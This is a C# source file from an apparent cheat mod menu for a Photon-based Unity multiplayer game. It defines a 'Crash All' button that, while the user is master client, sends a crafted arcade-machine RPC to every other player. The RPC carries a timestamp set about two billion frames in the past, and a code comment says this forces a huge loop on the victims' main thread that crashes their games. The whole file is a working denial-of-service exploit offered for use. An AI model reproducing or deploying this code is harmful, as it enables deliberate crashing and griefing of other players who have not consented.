using hamburbur.Mod_Backend;
using Photon.Pun;
using UnityEngine;

namespace hamburbur.Mods.OP;

[hamburburmod("Crash All [M]", "Crash people, you must be master", ButtonType.Fixed, AccessSetting.Public, EnabledType.Disabled, 0)]
public class MasterCrashAll : hamburburmod
{
    // Creates a 2billion frame loop on their main thread
    private const double Ticks         = 2147483000.0;
    private const double FrameDuration = 1.0 / 30.0;

    protected override void Pressed() => CrashAll();

    private static object[] Payload() =>
    [
            (short)0, (short)0, (short)0, (short)0, (short)0, (short)0,
            (byte)0, (short)0, (short)0, 0, (byte)0, false,
    ];

    private static bool Valid(out PhotonView view)
    {
        view = null;

        if (!PhotonNetwork.InRoom || !PhotonNetwork.IsMasterClient) return false;
        ArcadeMachine machine = Object.FindAnyObjectByType<ArcadeMachine>();

        if (!machine) return false;
        view = machine.GetComponent<PhotonView>();

        return view;
    }

    private static double Timestamp(double ticks) => PhotonNetwork.Time - ticks * FrameDuration;

    private static bool CrashAll()
    {
        if (!Valid(out PhotonView view)) return false;
        view.RPC("ArcadeGame_JoinGameData_RPC", RpcTarget.Others, Timestamp(Ticks), 0, Payload());

        return true;
    }
}